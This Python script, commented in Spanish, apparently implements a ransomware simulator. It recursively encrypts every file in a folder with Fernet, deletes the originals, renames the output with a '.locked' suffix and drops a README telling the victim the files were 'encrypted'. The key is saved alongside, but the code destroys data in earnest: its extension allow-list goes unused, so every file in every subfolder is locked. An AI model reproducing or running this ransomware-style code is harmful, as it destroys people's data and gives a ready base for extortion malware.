import pathlib, os
from pathlib import Path
# conda install cryptography
from cryptography.fernet import Fernet

# Extensiones que SÍ se cifrarán (configurable):
ALLOWED_EXTS = {".txt", ".jpg", ".jpeg", ".png", ".pdf", ".docx", ".xlsx", ".doc", ".mp4"}

def make_readme(folder: pathlib.Path):
    note = (
        "¡Tus archivos han sido 'encriptados'!\n\n"
        "No modifiques ningun archivo para poderlos recuperar correctamente\n"
        "solo carga el archivo .key o coloca la key generada por el programa.\n\n"
    )
    (folder / "README.txt").write_text(note)
    
def save_key(folder: pathlib.Path, key: bytes):
    (folder / "decrypt.key").write_bytes(key)    
    
# ---------------------------------------------------------------------
# Funciones de ayuda para filtrar archivos permitidos
# ---------------------------------------------------------------------
def list_allowed_files(folder: pathlib.Path):
    """
    Lista los archivos dentro de `folder` que tienen extensiones en ALLOWED_EXTS.
    Excluye archivos dentro de backups/ y archivos con sufijo '.locked'.
    """
    allowed = []
    for p in sorted(folder.iterdir()):
        if p.is_file():
            if p.name.startswith("README_RESCATE") or p.parent.name == "backups":
                continue
            if p.suffix == ".locked":
                continue
            if p.suffix.lower() in ALLOWED_EXTS:
                allowed.append(p)
    return allowed
    
    
def encrypt_with_fernet(folder: pathlib.Path, key: bytes):
    
    files_to_process = list_allowed_files(folder=folder)
    save_key(folder, key)
    
    f = Fernet(key)
    #encrypted = []
    
    # for p in files_to_process:
    #     print(p)
    
    for (root, dirs, files) in os.walk(folder):
        for file in files:
            print(f"{root}/{file}")
            path = Path(f"{root}/{file}")
            if path.suffix == ".key":
                continue
            if file == "cipherfile":
                continue
            data = path.read_bytes()
            token = f.encrypt(data)
            outp = path.with_suffix(path.suffix + ".locked")
            outp.write_bytes(token)
            path.unlink()
            #encrypted.append(outp)
        
    make_readme(folder)
    
    #return encrypted
    
def is_files_encrypt(folder: pathlib.Path):
    for f in sorted(folder.glob("*.locked")):
        return "disabled"
    return "normal"